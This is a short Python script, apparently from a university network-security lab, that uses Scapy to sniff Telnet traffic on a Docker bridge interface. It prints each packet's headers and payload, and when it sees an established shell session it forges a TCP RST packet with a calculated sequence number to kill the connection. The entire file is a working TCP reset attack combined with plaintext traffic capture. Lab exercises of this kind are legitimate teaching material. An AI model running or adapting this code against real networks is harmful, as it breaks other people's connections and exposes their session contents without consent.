# Automatic Packet Sniffing
# Jettapol Tuetrakul
# jt5326@nyu.edu

from scapy.all import *


def reset_packet(pkt):
    sniffed_ip = pkt[IP]  # Get Sniffed IP
    sniffed_tcp = pkt[TCP]  # Get Sniffed TCP

    # print packet details
    print(f"src ip: {sniffed_ip.src}")
    print(f"src dst: {sniffed_ip.dst}")
    print(f"src port: {sniffed_tcp.sport}")
    print(f"dest port: {sniffed_tcp.dport}")
    print(f"seq: {sniffed_tcp.seq}")
    print(f"ack: {sniffed_tcp.ack}")
    print(f"flags: {sniffed_tcp.flags}")
    print(f"payload: {sniffed_tcp.payload}")

    # Looking for a TELNET packet with PA flag and a payload that includes ":~$"
    # which signifies an established Telnet connection
    if (
        sniffed_tcp.sport == 23
        and sniffed_tcp.flags == "PA"
        and ":~$" in str(sniffed_tcp.payload)
    ):  # Found Established Telnet Connection
        print("==>reseting packet")
        # construct a packet and launch RST Attack
        ip = IP(src=sniffed_ip.src, dst=sniffed_ip.dst)  # Constructing IP
        new_seq = sniffed_tcp.seq + len(sniffed_tcp.payload)  # Calculate new SEQ number
        tcp = TCP(
            sport=23, dport=sniffed_tcp.dport, flags="R", seq=new_seq
        )  # Constructing TCP
        new_pkt = ip / tcp  # Constructing RST packet
        send(new_pkt, verbose=0)  # Send RST packet
        print("==>reset!!")


f = "tcp port 23"
sniff(
    iface="br-bd9c03445dd4", filter=f, prn=reset_packet
)  # Sniff packet from assigned interface
